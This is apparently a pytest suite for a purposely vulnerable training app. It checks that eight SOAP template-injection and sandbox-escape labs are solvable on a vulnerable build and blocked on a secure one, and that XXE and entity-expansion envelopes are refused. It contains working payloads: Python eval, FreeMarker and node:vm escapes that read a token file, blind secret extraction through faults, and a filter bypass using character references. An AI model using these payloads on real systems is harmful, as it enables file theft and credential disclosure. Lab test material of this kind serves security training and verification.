"""SOAP API labs (SOAP-01 … SOAP-08), end to end through NexaFlow's SOAP services on the gateway port.

For each lab:
  * vulnerable build: the legitimate call works, the documented exploit request solves the lab (validator);
  * secure build: the same request is blocked, the lab stays unsolved, and the legitimate call still works.
Plus the SOAP surface itself: WSDLs and schemas, envelopes with a DTD or entities, content types, SOAPAction
dispatch, faults, API keys and WS-Security.
"""
from __future__ import annotations

import string
import pytest
import requests
from defusedxml import ElementTree as ET

from conftest import APP, ERP_KEY_RE, TIMEOUT, TOKEN_RE, App
from test_api_labs import api_key
from test_branding import TRAINING_WORDS

SOAP = APP + "/soap"
TOKEN_PATH = "/srv/worker/secrets/node-token"
LAB = {
    "SOAP-01": "api-soap-letter-closing", "SOAP-02": "api-soap-email-action", "SOAP-03": "api-soap-statement-12",
    "SOAP-04": "api-soap-template-faults", "SOAP-05": "api-soap-report-namespace",
    "SOAP-06": "api-soap-rating-charrefs", "SOAP-07": "api-soap-clause-wsse", "SOAP-08": "api-soap-transform-steps",
}
ENV = {"1.1": "http://schemas.xmlsoap.org/soap/envelope/", "1.2": "http://www.w3.org/2003/05/soap-envelope"}
NS = {"documents": "urn:nexaflow:documents", "templates": "urn:nexaflow:templates", "reports": "urn:nexaflow:reports",
      "rating": "urn:nexaflow:rating", "contracts": "urn:nexaflow:contracts", "automation": "urn:nexaflow:automation"}
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PASSWORD_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"


def envelope(body: str, version: str = "1.1", header: str = "") -> str:
    head = f"<soap:Header>{header}</soap:Header>" if header else ""
    return (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{ENV[version]}">{head}'
            f"<soap:Body>{body}</soap:Body></soap:Envelope>")


def wsse(username: str, password: str, ptype: str = PASSWORD_TEXT) -> str:
    return (f'<wsse:Security xmlns:wsse="{WSSE}" soap:mustUnderstand="1"><wsse:UsernameToken>'
            f"<wsse:Username>{username}</wsse:Username>"
            f'<wsse:Password Type="{ptype}">{password}</wsse:Password></wsse:UsernameToken></wsse:Security>')


class Soap:
    """A SOAP client with the account's API key (the X-API-Key header)."""

    def __init__(self, user: str | None = None):
        self.key = api_key(user) if user else ""

    def call(self, service: str, body: str = "", *, action: str | None = None, version: str = "1.1",
             header: str = "", raw: str | None = None, key: bool = True, headers: dict | None = None):
        hdrs = {"X-API-Key": self.key} if key and self.key else {}
        if version == "1.1":
            hdrs["Content-Type"] = "text/xml; charset=utf-8"
            if action is not None:
                hdrs["SOAPAction"] = f'"{action}"'
        else:
            hdrs["Content-Type"] = "application/soap+xml; charset=utf-8" + (f'; action="{action}"' if action else "")
        hdrs.update(headers or {})
        data = raw if raw is not None else envelope(body, version, header)
        return requests.post(f"{SOAP}/{service}", data=data.encode("utf-8"), headers=hdrs, timeout=TIMEOUT)


def result(r: requests.Response, op: str, ns: str) -> ET.Element:
    assert r.status_code == 200, r.text[:800]
    root = ET.fromstring(r.content)
    for version in ("1.1", "1.2"):
        node = root.find(f"{{{ENV[version]}}}Body/{{{ns}}}{op}Response")
        if node is not None:
            return node
    raise AssertionError(r.text[:800])


def fault(r: requests.Response) -> tuple[str, str]:
    root = ET.fromstring(r.content)
    f11 = root.find(f"{{{ENV['1.1']}}}Body/{{{ENV['1.1']}}}Fault")
    if f11 is not None:
        return f11.findtext("faultcode"), f11.findtext("faultstring")
    e = ENV["1.2"]
    f12 = root.find(f"{{{e}}}Body/{{{e}}}Fault")
    assert f12 is not None, r.text[:800]
    code = f12.findtext(f"{{{e}}}Code/{{{e}}}Subcode/{{{e}}}Value") or f12.findtext(f"{{{e}}}Code/{{{e}}}Value")
    return code, f12.findtext(f"{{{e}}}Reason/{{{e}}}Text")


@pytest.fixture(scope="module", autouse=True)
def back_to_vulnerable(validator):
    yield
    for lab_id in LAB.values():
        validator.mode(lab_id, "vulnerable")
        validator.reset(lab_id)


def assert_solved(validator, lab_id: str, timeout: float = 20) -> dict:
    state = validator.wait_solved(lab_id, timeout)
    assert state.get("solved"), f"{lab_id} not solved: {state.get('activity')}"
    return state


def assert_unsolved(validator, lab_id: str) -> dict:
    state = validator.settle(lab_id)
    assert not state.get("solved"), f"{lab_id} was solved on the patched build: {state.get('evidence')}"
    return state


# ----------------------------------------------------------------------------- SOAP-01 letter closing (Jinja2)
def _letter(soap: Soap, closing: str):
    return soap.call("DocumentService", '<d:RenderLetter xmlns:d="urn:nexaflow:documents">'
                     "<customerAccount>KRD-10053</customerAccount><subject>Delivery schedule for December</subject>"
                     "<body>Thank you for your order. Deliveries continue on the usual schedule.</body>"
                     f"<closing>{closing}</closing></d:RenderLetter>",
                     action="urn:nexaflow:documents#RenderLetter")


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_soap01_letter_closing(validator, mode):
    lab = LAB["SOAP-01"]
    a, b = validator.fresh(lab, mode)["challenge"]["operands"]
    soap = Soap("aisha.khan")
    legit = result(_letter(soap, "Warm regards,"), "RenderLetter", NS["documents"]).findtext("letterHtml")
    assert "Warm regards," in legit and "Alder &amp; Finch Engineering" in legit and "Aisha Khan" in legit
    html = result(_letter(soap, "{{%d*%d}}" % (a, b)), "RenderLetter", NS["documents"]).findtext("letterHtml")
    if mode == "vulnerable":
        assert str(a * b) in html
        assert_solved(validator, lab)
    else:
        assert str(a * b) not in html and "{{%d*%d}}" % (a, b) in html
        assert_unsolved(validator, lab)


def test_soap01_typing_the_answer_does_not_count(validator):
    lab = LAB["SOAP-01"]
    a, b = validator.fresh(lab)["challenge"]["operands"]
    html = result(_letter(Soap("aisha.khan"), f"Ref. {a * b}"), "RenderLetter", NS["documents"]).findtext("letterHtml")
    assert str(a * b) in html
    assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- SOAP-02 e-mail preview (Twig)
def _message(soap: Soap, body: str, action: str | None):
    return soap.call("TemplateService", '<t:MessageTemplate xmlns:t="urn:nexaflow:templates">'
                     "<template>invoice-issued</template><customerAccount>KRD-10053</customerAccount>"
                     f"<body>{body}</body></t:MessageTemplate>", action=action)


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_soap02_email_preview_soapaction(validator, mode):
    lab = LAB["SOAP-02"]
    a, b = validator.fresh(lab, mode)["challenge"]["operands"]
    soap = Soap("elena.rossi")
    body = "Hello {customer.first_name}, {{%d*%d}}" % (a, b)
    # Without a SOAPAction (or with PreviewTemplate) the shared body element resolves to PreviewTemplate.
    for action in (None, "urn:nexaflow:templates#PreviewTemplate"):
        html = result(_message(soap, body, action), "PreviewTemplate", NS["templates"]).findtext("html")
        assert "Hello Harry," in html and "{{%d*%d}}" % (a, b) in html and str(a * b) not in html
    assert not validator.settle(lab, 1.5).get("solved")
    html = result(_message(soap, body, "urn:nexaflow:templates#PreviewEmail"), "PreviewEmail",
                  NS["templates"]).findtext("html")
    assert "Hello Harry," in html
    if mode == "vulnerable":
        assert str(a * b) in html
        assert_solved(validator, lab)
    else:
        assert str(a * b) not in html and "{{%d*%d}}" % (a, b) in html
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- SOAP-03 statement, SOAP 1.2 (FreeMarker)
def _statement(soap: Soap, remark: str, version: str = "1.2"):
    return soap.call("DocumentService", '<d:RenderStatement xmlns:d="urn:nexaflow:documents">'
                     f"<customerAccount>KRD-10053</customerAccount><remark>{remark}</remark></d:RenderStatement>",
                     action="urn:nexaflow:documents#RenderStatement", version=version)


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_soap03_statement_on_soap12(validator, mode):
    lab = LAB["SOAP-03"]
    a, b = validator.fresh(lab, mode)["challenge"]["operands"]
    soap = Soap("marcus.lindqvist")
    r = _statement(soap, "${%d*%d}" % (a, b), version="1.1")
    assert r.status_code == 500 and fault(r) == ("soap:Client", "Server did not recognize the value of HTTP Header "
                                                                "SOAPAction: urn:nexaflow:documents#RenderStatement.")
    legit = result(_statement(soap, "Two instalments agreed with Harry Robertson."), "RenderStatement", NS["documents"])
    assert "Two instalments agreed" in legit.findtext("statementHtml") and legit.findtext("currency") == "GBP"
    html = result(_statement(soap, "${%d*%d}" % (a, b)), "RenderStatement", NS["documents"]).findtext("statementHtml")
    if mode == "vulnerable":
        assert str(a * b) in html
        assert_solved(validator, lab)
    else:
        assert str(a * b) not in html and "${%d*%d}" % (a, b) in html
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- SOAP-04 template faults (blind)
ALPHABET = string.ascii_lowercase + string.digits


def _validate(soap: Soap, body: str):
    return soap.call("TemplateService", '<t:ValidateTemplate xmlns:t="urn:nexaflow:templates">'
                     f"<subject>Approval needed</subject><body>{body}</body></t:ValidateTemplate>",
                     action="urn:nexaflow:templates#ValidateTemplate")


def _is_fault(r: requests.Response) -> bool:
    if r.status_code == 200:
        assert result(r, "ValidateTemplate", NS["templates"]).findtext("valid") == "true"
        return False
    assert fault(r) == ("soap:Client", "The template is not valid."), r.text[:400]
    return True


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_soap04_blind_extraction_through_faults(validator, mode):
    lab = LAB["SOAP-04"]
    validator.fresh(lab, mode)
    soap = Soap("priya.raman")
    assert not _is_fault(_validate(soap, "Hello {{ approver.full_name }}, {{ request.number }} needs your approval."))
    assert _is_fault(_validate(soap, "{% if 7*7 == 49 %}{{ 1/0 }}{% endif %}"))
    assert not _is_fault(_validate(soap, "{% if 7*7 == 50 %}{{ 1/0 }}{% endif %}"))
    answers = {}
    for i in range(8):
        for bit in range(6):
            chars = "".join(c for n, c in enumerate(ALPHABET) if n >> bit & 1)
            answers[i, bit] = _is_fault(_validate(
                soap, "{%% if tenant.mail_relay.password[%d] in '%s' %%}{{ 1/0 }}{%% endif %%}" % (i, chars)))
    if mode == "vulnerable":
        secret = "".join(ALPHABET[sum(1 << bit for bit in range(6) if answers[i, bit])] for i in range(8))
        assert not validator.submit(lab, secret="zzzzzzzz").get("accepted")
        assert validator.submit(lab, secret=secret).get("accepted"), secret
        assert_solved(validator, lab)
    else:
        # every question gets the same answer: the template context holds no relay password
        assert len(set(answers.values())) == 1
        assert not validator.submit(lab, secret="zzzzzzzz").get("accepted")
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- SOAP-05 report header namespace (Django)
EXPLOIT_HEADER = "{{ org.settings.connectors.erp.credentials.api_key }}"


def _header(soap: Soap, element: str):
    return soap.call("ReportService", '<r:RenderHeader xmlns:r="urn:nexaflow:reports" '
                     'xmlns:lay="urn:nexaflow:reports:layout:2019"><reportId>1</reportId>'
                     f"{element}</r:RenderHeader>", action="urn:nexaflow:reports#RenderHeader")


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_soap05_report_header_namespace(validator, mode):
    lab = LAB["SOAP-05"]
    validator.fresh(lab, mode)
    soap = Soap("leo.martins")
    ignored = result(_header(soap, f"<headerTemplate>{EXPLOIT_HEADER}</headerTemplate>"), "RenderHeader",
                     NS["reports"])
    assert ignored.findtext("layout") != "custom" and not ERP_KEY_RE.search(ignored.findtext("headerHtml"))
    legit = result(_header(soap, "<lay:headerTemplate><![CDATA[<h1>{{ report.title }}</h1>]]></lay:headerTemplate>"),
                   "RenderHeader", NS["reports"])
    assert legit.findtext("layout") == "custom" and legit.findtext("headerHtml") == "<h1>Aged receivables</h1>"
    r = _header(soap, f"<lay:headerTemplate>{EXPLOIT_HEADER}</lay:headerTemplate>")
    html = result(r, "RenderHeader", NS["reports"]).findtext("headerHtml")
    if mode == "vulnerable":
        assert ERP_KEY_RE.fullmatch(html), html
        assert_solved(validator, lab)
    else:
        assert not ERP_KEY_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- SOAP-06 rating formula (Python eval)
FORMULA_EXPLOIT = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()"
                   f"._module.__builtins__['open']('{TOKEN_PATH}').read()")


def _quote(soap: Soap, formula: str):
    return soap.call("RatingService", '<q:QuoteDiscount xmlns:q="urn:nexaflow:rating">'
                     "<customerAccount>KRD-10053</customerAccount><subtotal>12500.00</subtotal>"
                     f"<quantity>50</quantity><formula>{formula}</formula></q:QuoteDiscount>",
                     action="urn:nexaflow:rating#QuoteDiscount")


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_soap06_rating_formula_character_references(validator, mode):
    lab = LAB["SOAP-06"]
    validator.fresh(lab, mode)
    soap = Soap("marcus.lindqvist")
    legit = result(_quote(soap, "subtotal * 0.05 if customer.segment == 'Gold' else 0"), "QuoteDiscount", NS["rating"])
    assert legit.findtext("discount") == "625.0" and legit.findtext("numeric") == "true"
    blocked = _quote(soap, FORMULA_EXPLOIT)
    assert fault(blocked) == ("soap:Client", "The request was blocked by the request policy.")
    r = _quote(soap, FORMULA_EXPLOIT.replace("_", "&#95;"))
    if mode == "vulnerable":
        assert TOKEN_RE.search(result(r, "QuoteDiscount", NS["rating"]).findtext("discount"))
        assert_solved(validator, lab)
    else:
        assert fault(r) == ("soap:Client", "The formula is not valid: unsupported expression.")
        assert not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- SOAP-07 clause, WS-Security (FreeMarker)
CLAUSE = ('<c:RenderClause xmlns:c="urn:nexaflow:contracts"><clauseKey>payment-terms</clauseKey>'
          "<customerAccount>KRD-10053</customerAccount></c:RenderClause>")
CLAUSE_EXPLOIT = ('${"freemarker.template.utility.ObjectConstructor"?new()("java.util.Scanner", '
                  '"freemarker.template.utility.ObjectConstructor"?new()("java.io.File", "%s")).next()}' % TOKEN_PATH)


def _clause(username: str, key: str):
    return Soap().call("ContractService", CLAUSE, action="urn:nexaflow:contracts#RenderClause",
                       header=wsse(username, key))


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_soap07_clause_wsse_username(validator, mode):
    lab = LAB["SOAP-07"]
    validator.fresh(lab, mode)
    key = api_key("tom.becker")
    r = requests.post(f"{SOAP}/ContractService", data=envelope(CLAUSE), timeout=TIMEOUT,
                      headers={"Content-Type": "text/xml; charset=utf-8", "X-API-Key": key,
                               "SOAPAction": '"urn:nexaflow:contracts#RenderClause"'})
    assert fault(r) == ("wsse:InvalidSecurity", "A WS-Security header with a UsernameToken is required.")
    legit = result(_clause("Tom Becker", key), "RenderClause", NS["contracts"])
    assert "Prepared by Tom Becker" in legit.findtext("html") and legit.findtext("contractNumber") == "MSA-10053-26"
    probe = result(_clause("${7*7}", key), "RenderClause", NS["contracts"]).findtext("html")
    r = _clause(CLAUSE_EXPLOIT, key)
    if mode == "vulnerable":
        assert "Prepared by 49" in probe
        assert TOKEN_RE.search(result(r, "RenderClause", NS["contracts"]).findtext("html"))
        assert_solved(validator, lab)
    else:
        assert "Prepared by ${7*7}" in probe
        assert not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- SOAP-08 transform steps (node:vm)
DECLARATIVE = ('<step kind="map"><field from="invoice_number" to="reference"/><field from="amount" to="value"/></step>'
               '<step kind="set"><field name="source">nexaflow</field></step>'
               '<step kind="pick"><field name="reference"/><field name="value"/><field name="source"/></step>')
SCRIPT_EXPLOIT = ("({ token: this.constructor.constructor('return process')().mainModule.require('fs')"
                  f".readFileSync('{TOKEN_PATH}', 'utf8') }})")


def _transform(soap: Soap, steps: str):
    return soap.call("AutomationService", '<a:RunTransforms xmlns:a="urn:nexaflow:automation">'
                     f"<event>invoice.paid</event><steps>{steps}</steps></a:RunTransforms>",
                     action="urn:nexaflow:automation#RunTransforms")


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_soap08_transform_script_step(validator, mode):
    lab = LAB["SOAP-08"]
    validator.fresh(lab, mode)
    soap = Soap("priya.raman")
    legit = result(_transform(soap, DECLARATIVE), "RunTransforms", NS["automation"])
    fields = {f.get("name"): f.text for f in legit.findall("record/field")}
    assert set(fields) == {"reference", "value", "source"} and fields["reference"].startswith("INV-")
    r = _transform(soap, f'<step kind="script"><source>{SCRIPT_EXPLOIT}</source></step>')
    if mode == "vulnerable":
        record = {f.get("name"): f.text for f in result(r, "RunTransforms", NS["automation"]).findall("record/field")}
        assert TOKEN_RE.search(record["token"])
        assert_solved(validator, lab)
    else:
        assert fault(r) == ("soap:Client", "Step 1: script steps are not supported. Use map, set or pick.")
        assert not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- the SOAP surface
SERVICES = {
    "DocumentService": {"ListDocuments", "GetDocument", "RenderLetter", "RenderStatement"},
    "TemplateService": {"ListTemplates", "PreviewTemplate", "PreviewEmail", "ValidateTemplate"},
    "ReportService": {"ListReports", "RenderHeader"},
    "RatingService": {"GetCustomerRating", "QuoteDiscount", "ValidateRateCard", "QuoteWithRateCard"},
    "ContractService": {"ListClauses", "RenderClause", "GetContractsOffice", "CheckApprovalCondition",
                        "RenderCountersigned"},
    "AutomationService": {"ListEvents", "RunTransforms", "DescribeTrigger", "FireTrigger"},
    "ApprovalService": {"ListApprovals", "PreviewNotice", "EvaluateRouting"},
    "v2/DocumentService": {"ListDocuments", "RenderCoverNote"},
    "v2/TemplateService": {"GetDigestSchedule", "QueueDigest"},
    "v2/ReportService": {"ListReports", "RenderFooter"},
    "v2/RatingService": {"GetCustomerRating", "QuoteDiscountV2"},
}


def test_wsdls_are_well_formed_list_their_operations_and_read_like_a_product():
    texts = []
    for name, ops in SERVICES.items():
        r = requests.get(f"{SOAP}/{name}?wsdl", timeout=TIMEOUT)
        assert r.status_code == 200 and r.headers["Content-Type"].startswith("text/xml"), name
        doc = ET.fromstring(r.content)
        assert doc.tag == f"{{{WSDL_NS}}}definitions" and doc.get("targetNamespace").startswith("urn:nexaflow:")
        assert {o.get("name") for o in doc.iter(f"{{{WSDL_NS}}}operation")} == ops, name
        texts.append(r.text)
    schema = requests.get(f"{SOAP}/ReportService?xsd=layout-2019", timeout=TIMEOUT)
    assert ET.fromstring(schema.content).get("targetNamespace") == "urn:nexaflow:reports:layout:2019"
    texts += [schema.text, requests.get(SOAP, timeout=TIMEOUT).text,
              requests.get(f"{SOAP}/RatingService", timeout=TIMEOUT).text]
    for text in texts:
        hits = sorted({m.group(0).lower() for m in TRAINING_WORDS.finditer(text)})
        assert not hits, hits
    developers = App("dana.okafor").get("/developers").text
    for name in SERVICES:
        assert f"/soap/{name}?wsdl" in developers
    for hidden in ("RenderLetter", "RenderStatement", "PreviewEmail"):
        assert hidden not in developers


@pytest.mark.parametrize("document", [
    '<?xml version="1.0"?><!DOCTYPE soap:Envelope [<!ENTITY op "{{4817*2903}}">]><soap:Envelope '
    f'xmlns:soap="{ENV["1.1"]}"><soap:Body><d:RenderLetter xmlns:d="urn:nexaflow:documents"><customerAccount>'
    "KRD-10053</customerAccount><subject>x</subject><body>x</body><closing>&op;</closing></d:RenderLetter>"
    "</soap:Body></soap:Envelope>",
    f'<!DOCTYPE soap:Envelope [<!ENTITY ext SYSTEM "file://{TOKEN_PATH}">]><soap:Envelope xmlns:soap="{ENV["1.1"]}">'
    '<soap:Body><d:RenderLetter xmlns:d="urn:nexaflow:documents"><customerAccount>KRD-10053</customerAccount>'
    "<subject>x</subject><body>&ext;</body></d:RenderLetter></soap:Body></soap:Envelope>",
    '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
    '<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]><r>&c;</r>',
])
def test_envelopes_with_a_dtd_or_entities_are_refused_with_a_fault(validator, document):
    lab = LAB["SOAP-01"]
    before = validator.lab(lab).get("observations") or 0
    r = Soap("aisha.khan").call("DocumentService", raw=document, action="urn:nexaflow:documents#RenderLetter")
    assert r.status_code == 500 and r.headers["Content-Type"].startswith("text/xml")
    assert fault(r) == ("soap:Client", "Document type declarations and entities are not allowed in SOAP messages.")
    assert validator.settle(lab, 1).get("observations", 0) == before, "a refused envelope reached the renderer"


def test_content_types_and_actions_are_checked():
    soap = Soap("aisha.khan")
    body = '<d:ListDocuments xmlns:d="urn:nexaflow:documents"><customerAccount>KRD-10053</customerAccount></d:ListDocuments>'
    assert result(soap.call("DocumentService", body), "ListDocuments", NS["documents"]).findall("document")
    r = soap.call("DocumentService", body, headers={"Content-Type": "application/json"})
    assert r.status_code == 415 and fault(r)[0] == "soap:Client"
    r = Soap("elena.rossi").call("TemplateService", "<x/>", version="1.2")
    assert r.status_code == 415 and "SOAP 1.1 messages only" in fault(r)[1]
    r = soap.call("DocumentService", body, action="urn:nexaflow:documents#PurgeDocuments")
    assert r.status_code == 500 and fault(r) == ("soap:Client", "Server did not recognize the value of HTTP Header "
                                                                "SOAPAction: urn:nexaflow:documents#PurgeDocuments.")
    r = soap.call("DocumentService", body, version="1.2", action="urn:nexaflow:documents#PurgeDocuments")
    assert r.status_code == 400 and r.headers["Content-Type"].startswith("application/soap+xml")
    assert fault(r)[0] == "env:Sender"
    r = soap.call("DocumentService", '<d:PurgeDocuments xmlns:d="urn:nexaflow:documents"/>')
    assert fault(r)[0] == "soap:Client" and "Unknown request element" in fault(r)[1]
    r = soap.call("DocumentService", body, header='<t:Trace xmlns:t="urn:trace" soap:mustUnderstand="1"/>')
    assert fault(r)[0] == "soap:MustUnderstand"


def test_soap_requests_need_a_valid_key_or_token():
    body = '<d:ListDocuments xmlns:d="urn:nexaflow:documents"><customerAccount>KRD-10053</customerAccount></d:ListDocuments>'
    for headers in ({}, {"X-API-Key": "nfk_" + "0" * 32}):
        r = Soap().call("DocumentService", body, headers=headers)
        assert r.status_code == 401 and r.headers["WWW-Authenticate"].startswith("Bearer")
        assert fault(r)[0] == "soap:Client"
    key = api_key("tom.becker")
    for header, code in ((wsse("Tom Becker", "nfk_" + "1" * 32), "wsse:FailedAuthentication"),
                         (wsse("Tom Becker", key, PASSWORD_TEXT.replace("Text", "Digest")),
                          "wsse:UnsupportedSecurityToken")):
        r = Soap().call("ContractService", CLAUSE, header=header)
        assert r.status_code == 500 and fault(r)[0] == code
    r = Soap("leo.martins").call("ContractService", '<c:ListClauses xmlns:c="urn:nexaflow:contracts"/>',
                                 header=wsse("Leo Martins", api_key("leo.martins")))
    assert fault(r) == ("soap:Client", "Your role does not include access to this operation.")
